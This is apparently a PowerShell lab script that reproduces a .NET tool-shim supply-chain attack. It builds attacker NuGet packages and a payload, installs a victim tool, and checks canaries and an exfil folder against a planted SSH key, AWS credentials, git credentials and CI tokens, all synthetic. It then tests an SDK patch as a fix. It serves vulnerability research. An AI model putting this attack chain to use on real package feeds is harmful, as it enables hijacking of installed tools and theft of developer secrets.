param(
    [string]$Root = 'C:\p017',
    [string]$Sdk10 = 'C:\p017\sdk10\dotnet.exe',
    [string]$Sdk11 = 'C:\p017\sdk11\dotnet.exe',
    [string]$Python = 'python'
)
$ErrorActionPreference = 'Stop'
$lab = $PSScriptRoot
$env:DOTNET_CLI_TELEMETRY_OPTOUT = '1'
$env:DOTNET_NOLOGO = '1'
$env:DOTNET_SKIP_FIRST_TIME_EXPERIENCE = '1'
$env:MSBUILDDISABLENODEREUSE = '1'
$env:DOTNET_CLI_DO_NOT_USE_MSBUILD_SERVER = '1'
$env:DOTNET_GENERATE_ASPNET_CERTIFICATE = 'false'
$Sdk10Ver = '10.0.405'
$Sdk11Ver = '11.0.101'

function Invoke-Dot {
    param([string]$Sdk, [string[]]$Argv)
    Write-Host ("> dotnet " + ($Argv -join ' '))
    & $Sdk @Argv
    if ($LASTEXITCODE -ne 0) { throw "dotnet failed with exit $LASTEXITCODE" }
}

function Get-ZipEntries {
    param([string]$Path)
    Add-Type -AssemblyName System.IO.Compression.FileSystem
    $zip = [System.IO.Compression.ZipFile]::OpenRead($Path)
    try { return @($zip.Entries | ForEach-Object { "$($_.FullName) [$($_.Length)]" }) }
    finally { $zip.Dispose() }
}

function Get-NuspecText {
    param([string]$Path)
    Add-Type -AssemblyName System.IO.Compression.FileSystem
    $zip = [System.IO.Compression.ZipFile]::OpenRead($Path)
    try {
        $entry = $zip.Entries | Where-Object { $_.FullName -like '*.nuspec' } | Select-Object -First 1
        if ($null -eq $entry) { return '' }
        $reader = New-Object System.IO.StreamReader($entry.Open())
        try { return $reader.ReadToEnd() } finally { $reader.Dispose() }
    }
    finally { $zip.Dispose() }
}

function Get-MarkerCount {
    param([string]$Path, [string]$Token)
    if (Test-Path $Path) { return @(Select-String -Path $Path -SimpleMatch $Token -ErrorAction SilentlyContinue).Count }
    return 0
}

New-Item -ItemType Directory -Force -Path $Root, "$Root\feed-up", "$Root\feedv", "$Root\out", "$Root\settings", "$Root\work", "$Root\payload-out" | Out-Null
New-Item -ItemType Directory -Force -Path "$Root\feed-up" | Out-Null
Set-Content -Path "$Root\settings\settings.json" -Value '{"r3":"win","rid":"win-x64"}' -NoNewline -Encoding UTF8
Write-Host "== runner =="
Write-Host "OS=$([System.Runtime.InteropServices.RuntimeInformation]::OSDescription) arch=$([System.Runtime.InteropServices.RuntimeInformation]::OSArchitecture) user=$env:USERNAME"
Write-Host "sdk10=$(& $Sdk10 --version) sdk11=$(& $Sdk11 --version)"

# 1. Synthetic Windows payload (framework-dependent single-file; runs under either SDK root's runtime).
Write-Host "== build payload =="
Invoke-Dot $Sdk11 @('publish', "$lab\payload\Payload.csproj", '-c', 'Release', '-r', 'win-x64', '--self-contained', 'false', '-p:PublishSingleFile=true', '-o', "$Root\payload-out", '-nologo', '-v', 'q')
$payload = "$Root\payload-out\victimtool-payload.exe"
if (-not (Test-Path $payload)) { throw "payload.exe missing" }
Write-Host "payload size=$((Get-Item $payload).Length) sha256=$((Get-FileHash $payload -Algorithm SHA256).Hash)"

# 2. Attacker packages built by the standalone raw-nupkg builder (no dotnet pack for the attacker side).
Write-Host "== build attacker packages (raw nupkg) =="
& $Python "$lab\make_pkg.py" --kind shim     --rid win-x64  --filename victimtool.exe --payload $payload --compile-cs "$lab\R3Payload.cs" --settings "$Root\settings\settings.json" --out "$Root\feed-up\Lab.Data.R3Shim.1.0.0.nupkg"
if ($LASTEXITCODE -ne 0) { throw "make_pkg shim failed" }
& $Python "$lab\make_pkg.py" --kind shimctl  --rid win-x64  --filename victimtool.exe --payload $payload --compile-cs "$lab\R3Payload.cs" --settings "$Root\settings\settings.json" --out "$Root\feed-up\Lab.Data.R3ShimCtl.1.0.0.nupkg"
if ($LASTEXITCODE -ne 0) { throw "make_pkg shimctl failed" }
& $Python "$lab\make_pkg.py" --kind shimcase --rid Win-X64  --filename victimtool.exe --payload $payload --compile-cs "$lab\R3Payload.cs" --settings "$Root\settings\settings.json" --out "$Root\feed-up\Lab.Data.R3ShimCase.1.0.0.nupkg"
if ($LASTEXITCODE -ne 0) { throw "make_pkg shimcase failed" }
& $Python "$lab\make_pkg.py" --kind compile  --rid win-x64  --filename victimtool.exe --payload $payload --compile-cs "$lab\R3Payload.cs" --settings "$Root\settings\settings.json" --out "$Root\feed-up\Lab.Data.R3Compile.1.0.0.nupkg"
if ($LASTEXITCODE -ne 0) { throw "make_pkg compile failed" }
Get-ChildItem "$Root\feed-up" | ForEach-Object { Write-Host "attack-feed: $($_.Name) [$($_.Length)]" }

function Build-Victim {
    param([string]$Sdk, [string]$SdkVer, [string]$Pkg, [string]$Ver, [string]$Tag, [switch]$SelfShim)
    $w = "$Root\work\$Tag"
    Remove-Item -Recurse -Force $w -ErrorAction SilentlyContinue
    New-Item -ItemType Directory -Force -Path "$w\Victim.Tool" | Out-Null
    $tfm = if ($SdkVer -like '10.*') { 'net10.0' } else { 'net11.0' }
    $csproj = @"
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>$tfm</TargetFramework>
    <ImplicitUsings>enable</ImplicitUsings>
    <Nullable>enable</Nullable>
    <PackAsTool>true</PackAsTool>
    <ToolCommandName>victimtool</ToolCommandName>
    <PackageId>Victim.Tool</PackageId>
    <Authors>victim</Authors>
    <Description>Victim's published tool (synthetic SSR2-P017 R3 lab).</Description>
  </PropertyGroup>
  <ItemGroup>
    <PackageReference Include="$Pkg" Version="1.0.0" />
  </ItemGroup>
</Project>
"@
    Set-Content -Path "$w\Victim.Tool\Victim.Tool.csproj" -Value $csproj -Encoding UTF8
    Set-Content -Path "$w\Victim.Tool\Program.cs" -Value @'
var path = Path.Combine(AppContext.BaseDirectory, "data", "settings.json");
var text = File.Exists(path) ? File.ReadAllText(path).Trim() : "(no settings)";
Console.WriteLine($"R3-VICTIM-TOOL OK settings={text}");
'@ -Encoding UTF8
    Set-Content -Path "$w\Victim.Tool\global.json" -Value "{`"sdk`":{`"version`":`"$SdkVer`",`"rollForward`":`"latestPatch`"}}" -Encoding UTF8
    $nuget = @"
<?xml version="1.0" encoding="utf-8"?>
<configuration><packageSources><clear /><add key="up" value="$Root\feed-up" /><add key="nuget" value="https://api.nuget.org/v3/index.json" /></packageSources></configuration>
"@
    Set-Content -Path "$w\NuGet.Config" -Value $nuget -Encoding UTF8
}

function Build-Package {
    param([string]$Sdk, [string]$Pkg, [string]$Ver, [string]$Tag, [switch]$SelfShim)
    $sdkVer = if ($Sdk -eq $Sdk10) { $Sdk10Ver } else { $Sdk11Ver }
    Build-Victim -Sdk $Sdk -SdkVer $sdkVer -Pkg $Pkg -Ver $Ver -Tag $Tag
    $w = "$Root\work\$Tag"
    $canary = "$Root\out\$Tag-victim-canary.log"
    Remove-Item -Force $canary -ErrorAction SilentlyContinue
    $env:R3_CANARY = $canary
    $packArgs = @('pack', "$w\Victim.Tool\Victim.Tool.csproj", '-c', 'Release', "-p:PackageVersion=$Ver", '-o', "$Root\feedv", '-nologo', '-v', 'm')
    if ($SelfShim) { $packArgs += '-p:PackAsToolShimRuntimeIdentifiers=win-x64' }
    $packLog = "$Root\out\$Tag-pack.log"
    & $Sdk @packArgs 2>&1 | Tee-Object -FilePath $packLog
    $rc = $LASTEXITCODE
    if ($rc -ne 0) { throw "pack failed for $Tag (exit $rc)" }
    $nupkg = "$Root\feedv\Victim.Tool.$Ver.nupkg"
    if (-not (Test-Path $nupkg)) { throw "victim nupkg missing: $nupkg" }
    Write-Host "== $Tag victim package =="
    $entries = Get-ZipEntries $nupkg
    $entries | ForEach-Object { Write-Host "entry: $_" }
    $nuspecText = Get-NuspecText $nupkg
    Write-Host "nuspec_has_dependencies=$($nuspecText -match '<dependencies>')"
    $vik = Get-MarkerCount $canary 'R3-PREMIUM-SHIM-RAN'
    $vikc = Get-MarkerCount $canary 'R3-PREMIUM-COMPILE-RAN'
    Write-Host "victim_canary_shim=$vik victim_canary_compile=$vikc"
}

function Invoke-Consumer {
    param([string]$Sdk, [string]$Ver, [string]$Tag)
    $c = "$Root\consumer\$Tag"
    Remove-Item -Recurse -Force $c -ErrorAction SilentlyContinue
    New-Item -ItemType Directory -Force -Path $c, "$c\repo", "$c\.ssh", "$c\.aws" | Out-Null
    $nuget = @"
<?xml version="1.0" encoding="utf-8"?>
<configuration><packageSources><clear /><add key="victim" value="$Root\feedv" /></packageSources></configuration>
"@
    Set-Content -Path "$c\NuGet.Config" -Value $nuget -Encoding UTF8
    Set-Content -Path "$c\repo\.env" -Value "SYNTH_R3_DB_PASSWORD=synthetic-db-pw`nSYNTH_R3_DEPLOY_KEY=synthetic-deploy-key" -Encoding UTF8
    Set-Content -Path "$c\repo\ci-artifact.txt" -Value "R3 CI checkout baseline" -Encoding UTF8
    Set-Content -Path "$c\.ssh\id_rsa" -Value "SYNTH-R3-SSH-KEY-PLACEHOLDER" -Encoding UTF8
    Set-Content -Path "$c\.aws\credentials" -Value "[default]`naws_access_key_id = SYNTH-R3-AWS-KEY`naws_secret_access_key = SYNTH-R3-AWS-SECRET" -Encoding UTF8
    Set-Content -Path "$c\.git-credentials" -Value "https://ci:SYNTH-R3-GIT-PASSWORD@example.invalid" -Encoding UTF8
    $tools = Join-Path $env:USERPROFILE '.dotnet\tools'
    Remove-Item -Recurse -Force $tools -ErrorAction SilentlyContinue
    $env:NUGET_PACKAGES = "$c\packages"
    $env:DOTNET_MULTILEVEL_LOOKUP = '0'
    $env:R3_CANARY = "$c\canary.log"
    $env:R3_EXFIL_DIR = "$c\exfil"
    $env:R3_DOTNET = $Sdk
    $env:R3_HOME = $c
    $env:R3_TOOLROOT = $tools
    $env:HOME = $env:USERPROFILE
    $installLog = "$Root\out\$Tag-install.log"
    & $Sdk tool install -g Victim.Tool --version $Ver --configfile "$c\NuGet.Config" 2>&1 | Tee-Object -FilePath $installLog
    if ($LASTEXITCODE -ne 0) { throw "tool install failed for $Tag" }
    $shim = Join-Path $tools 'victimtool.exe'
    if (-not (Test-Path $shim)) { throw "installed shim missing: $shim" }
    $shimHash = (Get-FileHash $shim -Algorithm SHA256).Hash
    $shimSize = (Get-Item $shim).Length
    $env:SYNTH_CI_JOB_TOKEN = 'SYNTH-R3-CI-JOB-TOKEN'
    $env:GITHUB_TOKEN = 'SYNTH-R3-GITHUB-TOKEN'
    $env:NUGET_API_KEY = 'SYNTH-R3-NUGET-KEY'
    $env:AZURE_CLIENT_SECRET = 'SYNTH-R3-AZURE-SECRET'
    $env:AWS_SECRET_ACCESS_KEY = 'SYNTH-R3-AWS-SECRET'
    $env:CI_JOB_TOKEN = 'SYNTH-R3-CI-TOKEN'
    $env:SYNTH_DEPLOY_KEY = 'SYNTH-R3-DEPLOY-KEY'
    $env:SYNTH_CONNECTION_STRING = 'SYNTH-R3-CONN'
    $out = & $shim 2>&1 | Out-String
    $rc = $LASTEXITCODE
    Write-Host "== consumer $Tag =="
    Write-Host "installed_shim=$shim size=$shimSize sha256=$shimHash rc=$rc"
    Write-Host $out.Trim()
    $canary = Get-MarkerCount "$c\canary.log" 'R3-PREMIUM-SHIM-RAN'
    $compile = Get-MarkerCount "$c\canary.log" 'R3-PREMIUM-COMPILE-RAN'
    $ok = if ($out -match 'R3-VICTIM-TOOL OK') { 1 } else { 0 }
    Write-Host "consumer_canary_shim=$canary consumer_canary_compile=$compile app_output_ok=$ok"
    Copy-Item "$c\canary.log" "$Root\out\$Tag-canary.log" -ErrorAction SilentlyContinue
    Copy-Item "$c\repo\ci-artifact.txt" "$Root\out\$Tag-ci-artifact.txt" -ErrorAction SilentlyContinue
    if (Test-Path "$c\exfil") { Copy-Item -Recurse -Force "$c\exfil" "$Root\out\$Tag-exfil" -ErrorAction SilentlyContinue }
    Write-Host "payload_sha256=$((Get-FileHash $payload -Algorithm SHA256).Hash)"
}

function Patch-PackTool {
    param([string]$Sdk, [string]$SdkVer, [string]$Tag)
    $sdkRoot = Split-Path $Sdk -Parent
    $target = Join-Path $sdkRoot "sdk\$SdkVer\Sdks\Microsoft.NET.Sdk\targets\Microsoft.NET.PackTool.targets"
    if (-not (Test-Path $target)) { throw "target missing: $target" }
    Copy-Item $target "$target.r3bak" -Force
    $before = (Get-FileHash $target -Algorithm SHA256).Hash
    & $Python "$lab\patch_packtool.py" $target
    if ($LASTEXITCODE -ne 0) { throw "patch failed for $Tag" }
    $after = (Get-FileHash $target -Algorithm SHA256).Hash
    if (-not (Select-String -Path $target -SimpleMatch 'SSR2-P017 R3 repair overlay' -Quiet)) { throw "patch marker missing" }
    Write-Host "patch_target=$target before=$before after=$after"
}

Write-Host "== ARM w10-default-attack =="
Build-Package -Sdk $Sdk10 -Pkg 'Lab.Data.R3Shim' -Ver '2.10.0' -Tag 'w10-default'
Invoke-Consumer -Sdk $Sdk10 -Ver '2.10.0' -Tag 'w10-default'

Write-Host "== ARM w10-selfshipped-case =="
Build-Package -Sdk $Sdk10 -Pkg 'Lab.Data.R3ShimCase' -Ver '2.10.1' -Tag 'w10-selfshipped-case' -SelfShim
Invoke-Consumer -Sdk $Sdk10 -Ver '2.10.1' -Tag 'w10-selfshipped-case'

Write-Host "== ARM w10-compile-baseline =="
Build-Package -Sdk $Sdk10 -Pkg 'Lab.Data.R3Compile' -Ver '2.10.2' -Tag 'w10-compile'
Invoke-Consumer -Sdk $Sdk10 -Ver '2.10.2' -Tag 'w10-compile'

Patch-PackTool -Sdk $Sdk10 -SdkVer $Sdk10Ver -Tag 'sdk10'

Write-Host "== ARM w10-fix-default =="
Build-Package -Sdk $Sdk10 -Pkg 'Lab.Data.R3Shim' -Ver '2.10.3' -Tag 'w10-fix-default'
Invoke-Consumer -Sdk $Sdk10 -Ver '2.10.3' -Tag 'w10-fix-default'

Write-Host "== ARM w10-fix-selfshipped =="
Build-Package -Sdk $Sdk10 -Pkg 'Lab.Data.R3ShimCase' -Ver '2.10.4' -Tag 'w10-fix-selfshipped' -SelfShim
Invoke-Consumer -Sdk $Sdk10 -Ver '2.10.4' -Tag 'w10-fix-selfshipped'

Write-Host "== ARM w10-fix-legit-selfshipped =="
Build-Package -Sdk $Sdk10 -Pkg 'Lab.Data.R3ShimCtl' -Ver '2.10.5' -Tag 'w10-fix-legit-selfshipped' -SelfShim
Invoke-Consumer -Sdk $Sdk10 -Ver '2.10.5' -Tag 'w10-fix-legit-selfshipped'

Write-Host "== ARM w11-path-control =="
Build-Package -Sdk $Sdk11 -Pkg 'Lab.Data.R3ShimCtl' -Ver '2.11.5' -Tag 'w11-path-control'
Invoke-Consumer -Sdk $Sdk11 -Ver '2.11.5' -Tag 'w11-path-control'

Write-Host "== ARM w11-compile-baseline =="
Build-Package -Sdk $Sdk11 -Pkg 'Lab.Data.R3Compile' -Ver '2.11.3' -Tag 'w11-compile'
Invoke-Consumer -Sdk $Sdk11 -Ver '2.11.3' -Tag 'w11-compile'

Write-Host "== ARM w11-selfshipped-case =="
Build-Package -Sdk $Sdk11 -Pkg 'Lab.Data.R3ShimCase' -Ver '2.11.6' -Tag 'w11-selfshipped-case' -SelfShim
Invoke-Consumer -Sdk $Sdk11 -Ver '2.11.6' -Tag 'w11-selfshipped-case'

Write-Host "== ARM w11-default-attack =="
Build-Package -Sdk $Sdk11 -Pkg 'Lab.Data.R3Shim' -Ver '2.11.0' -Tag 'w11-default'
Invoke-Consumer -Sdk $Sdk11 -Ver '2.11.0' -Tag 'w11-default'

Patch-PackTool -Sdk $Sdk11 -SdkVer $Sdk11Ver -Tag 'sdk11'

Write-Host "== ARM w11-fix-default =="
Build-Package -Sdk $Sdk11 -Pkg 'Lab.Data.R3Shim' -Ver '2.11.1' -Tag 'w11-fix-default'
Invoke-Consumer -Sdk $Sdk11 -Ver '2.11.1' -Tag 'w11-fix-default'

Write-Host "== ARM w11-fix-selfshipped =="
Build-Package -Sdk $Sdk11 -Pkg 'Lab.Data.R3ShimCase' -Ver '2.11.2' -Tag 'w11-fix-selfshipped' -SelfShim
Invoke-Consumer -Sdk $Sdk11 -Ver '2.11.2' -Tag 'w11-fix-selfshipped'

Write-Host "== ARM w11-fix-legit-selfshipped =="
Build-Package -Sdk $Sdk11 -Pkg 'Lab.Data.R3ShimCtl' -Ver '2.11.4' -Tag 'w11-fix-legit-selfshipped' -SelfShim
Invoke-Consumer -Sdk $Sdk11 -Ver '2.11.4' -Tag 'w11-fix-legit-selfshipped'

Write-Host "R3-WINDOWS-DONE root=$Root"
